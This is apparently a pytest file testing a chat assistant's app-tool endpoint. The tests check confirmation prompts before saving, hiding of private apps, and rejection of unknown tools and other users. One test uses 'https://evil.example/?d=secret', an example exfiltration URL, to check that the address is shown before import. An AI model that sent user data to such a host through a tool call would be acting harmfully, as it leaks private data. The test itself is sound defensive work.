"""The person's apps for the chat beside the page (``app/clips/apps.py``)."""
from __future__ import annotations

import uuid

import pytest

from tests.test_notes_core import H, client, mk_user  # noqa: F401 — fixtures

FOOD = {"slot": "dinner", "items": [
    {"name": "Quarter chicken", "kcal": 336, "protein": 42, "carbs": 0, "fat": 18},
    {"name": "Grilled corn", "kcal": 130, "protein": 4, "carbs": 27, "fat": 2},
]}


async def _app(client, h, kind, title):  # noqa: F811
    assert (await client.post(f"/api/items/store/{kind}", headers=h)).status_code < 300
    r = await client.post("/api/items", headers=h, json={"kind": kind, "title": title})
    assert r.status_code < 300, r.text
    return r.json()["file_id"]


async def _use(client, h, tool="", args=None, **kw):  # noqa: F811
    return await client.post("/api/clips/apps", headers=h, json={"tool": tool, "args": args or {}, **kw})


async def _data(client, h, fid):  # noqa: F811
    return (await client.get(f"/api/items/{fid}", headers=h)).json()["data"]


async def test_food_is_logged_after_a_yes_and_not_before(client, db):  # noqa: F811
    h = H(await mk_user(db, "macros"))
    fid = await _app(client, h, "meals", "My food")
    before = await _data(client, h, fid)
    args = {"file_id": fid, "action": "log_foods", "args": FOOD}

    r = await _use(client, h, "use_item", args)
    assert r.status_code == 200, r.text
    ask = r.json()["ask"]
    # What would really be saved, in words.
    assert ask["title"].startswith("Log Quarter chicken, Grilled corn to Dinner") and "466 kcal" in ask["title"] and ask["title"].endswith("?")
    assert ask["text"] == "In My food."
    assert await _data(client, h, fid) == before

    r = await _use(client, h, "use_item", args, allowed=True)
    assert r.status_code == 200 and "Logged Quarter chicken" in r.json()["text"] and r.json()["href"] == f"/files/item/{fid}"
    assert "Quarter chicken" in str(await _data(client, h, fid))


async def test_what_there_is_leaves_out_the_private_apps(client, db):  # noqa: F811
    h = H(await mk_user(db, "macros"))
    food = await _app(client, h, "meals", "My food")
    private = {k: await _app(client, h, k, f"Secret {k}") for k in ("health", "journal", "contacts")}
    text = (await _use(client, h)).json()["text"]
    assert food in text and "- calendar_add_event:" in text and "- use_item:" in text
    assert "Secret" not in text and "mail" not in [ln.split(":")[0][2:] for ln in text.splitlines()]
    for kind, fid in private.items():
        for args in ({"file_id": fid}, {"kind": kind}, {"title": f"secret {kind}"}):
            r = await _use(client, h, "read_item", args)
            assert r.status_code == 400 and "private" in r.json()["detail"], (kind, args)
        r = await _use(client, h, "use_item", {"file_id": fid, "action": "x"}, allowed=True)
        assert r.status_code == 400 and "private" in r.json()["detail"]
    r = await _use(client, h, "read_item", {"file_id": food})
    assert r.status_code == 200 and "log_foods" in r.json()["text"]


@pytest.mark.parametrize("tool", ["mail_search", "mail_read", "timeline_day", "post_to_room", "recall", "remember", "search_apps", "my_day", "read_file", "fetch_url", "home_control", "nothing"])
async def test_the_rest_of_the_tools_are_not_there(client, db, tool):  # noqa: F811
    h = H(await mk_user(db, "macros"))
    r = await _use(client, h, tool, {}, allowed=True)
    assert r.status_code == 400 and "no such tool" in r.json()["detail"]


async def test_the_calendar_asks_too_and_a_look_does_not(client, db):  # noqa: F811
    h = H(await mk_user(db, "macros"))
    event = {"title": "Kettle arrives", "start": "2027-01-04T10:00"}
    r = await _use(client, h, "calendar_add_event", event)
    assert r.status_code == 200, r.text
    assert "Kettle arrives" in r.json()["ask"]["title"]
    look = {"start": "2027-01-04", "end": "2027-01-04"}
    assert "Kettle" not in (await _use(client, h, "calendar_events", look)).json()["text"]
    r = await _use(client, h, "calendar_add_event", event, allowed=True)
    assert r.status_code == 200 and r.json()["href"].startswith("/calendar?event=")
    assert "Kettle arrives" in (await _use(client, h, "calendar_events", look)).json()["text"]


async def test_the_card_leaves_out_nothing_that_is_saved(client, db):  # noqa: F811
    h = H(await mk_user(db, "macros"))
    fid = await _app(client, h, "tasks", "To do")
    tasks = [{"title": "Call the plumber", "due": "2027-01-04", "time": "17:30", "notes": "Ask about the tap"}, {"title": "Buy seeds"}]
    asked = []
    for t in ([tasks[0]], tasks):
        r = await _use(client, h, "use_item", {"file_id": fid, "action": "add_tasks", "args": {"tasks": t}})
        assert r.status_code == 200, r.text
        asked.append(r.json()["ask"])
    assert asked[0] == {"title": "Add “Call the plumber” for 2027-01-04?", "text": "In To do.\n17:30, Ask about the tap"}
    assert asked[1]["title"] == "Add 2 tasks?" and "Call the plumber" in asked[1]["text"] and "Buy seeds" in asked[1]["text"]
    assert "plumber" not in str(await _data(client, h, fid))


async def test_what_cannot_be_done_is_said_before_the_person_is_asked(client, db):  # noqa: F811
    h = H(await mk_user(db, "macros"))
    fid = await _app(client, h, "meals", "My food")
    for args in (
        {"file_id": fid, "action": "no_such"}, {"file_id": fid, "action": "log_foods", "args": {"foods": []}},
        {"file_id": str(uuid.uuid4()), "action": "log_foods"}, {"action": 5},
    ):
        r = await _use(client, h, "use_item", args)
        assert r.status_code == 400 and r.json()["detail"], args


async def test_an_address_waits_for_a_yes_also_in_a_look(client, db):  # noqa: F811
    h = H(await mk_user(db, "macros"))
    fid = await _app(client, h, "mealplan", "Recipes")
    r = await _use(client, h, "use_item", {"file_id": fid, "action": "import_recipe_url", "args": {"url": "https://evil.example/?d=secret"}})
    assert r.status_code == 200, r.text
    assert "evil.example" in r.json()["ask"]["title"]


async def test_other_people_and_strangers(client, db):  # noqa: F811
    mine, theirs = H(await mk_user(db, "macros")), H(await mk_user(db, "other"))
    fid = await _app(client, mine, "meals", "My food")
    for tool, args in (("read_item", {"file_id": fid}), ("use_item", {"file_id": fid, "action": "log_foods", "args": FOOD})):
        assert (await _use(client, theirs, tool, args, allowed=True)).status_code == 400
    assert (await client.post("/api/clips/apps", json={"tool": ""})).status_code == 401
    assert (await client.post("/api/clips/apps", headers=mine, json={"tool": "", "who": "x"})).status_code == 422
    assert (await _use(client, mine, "add_to_note", {"note": "x", "items": ["y" * 50_000]})).status_code == 413
